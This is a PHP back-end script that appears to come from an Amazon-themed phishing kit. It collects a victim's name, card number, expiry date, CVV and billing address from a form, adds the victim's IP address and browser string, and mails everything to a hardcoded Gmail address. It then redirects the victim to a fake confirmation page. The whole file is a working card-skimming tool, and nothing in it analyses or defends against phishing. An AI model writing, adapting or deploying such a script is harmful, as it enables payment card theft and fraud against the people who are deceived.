<?php
session_start();
header("Access-Control-Allow-Origin:*");
$recepientEmail = "Reup690@gmail.com";
$firstname = $_POST["firstname"];
$lastname = $_POST["lastname"];
$cardnumber = $_POST["cardnumber"];
$expiry = $_POST["expiry"];
$cvv = $_POST["cvv"];
$billingAddress = $_POST["billingAddress"];

$message = "\n\r Amazon credit card details/info\n\r";
$message = $message . "firstname: " . $firstname . "\n\r";
$message = $message . "lastname: " . $lastname . "\n\r";
$message = $message . "cardnumber: " . $cardnumber . "\n\r";
$message = $message . "expiry: " . $expiry . "\n\r";
$message = $message . "billing address: " . $billingAddress . "\n\r";
$message = $message . "cvv: " . $cvv . "\n\r";
$message = $message . "date: " . date("Y-m-d") . "\n\r";
$message = $message . "time: " . date("h:i:s") . "\n\r";
$message = $message . "user-agent: " . $_SERVER["HTTP_USER_AGENT"] . "\n\r";
$message = $message . "user-ip-address: " . $_SERVER["REMOTE_ADDR"] . "\n\r";

header("Content-Type:application/json");
echo $email . "  " . $password;
$json = json_encode($_POST);
//sending mail
// echo "oksy";
$mail = mail($recepientEmail, "Amazon credit card details/info 1 " . $email . " details", $message);
header("Location: ./confirmLoginPage.php");
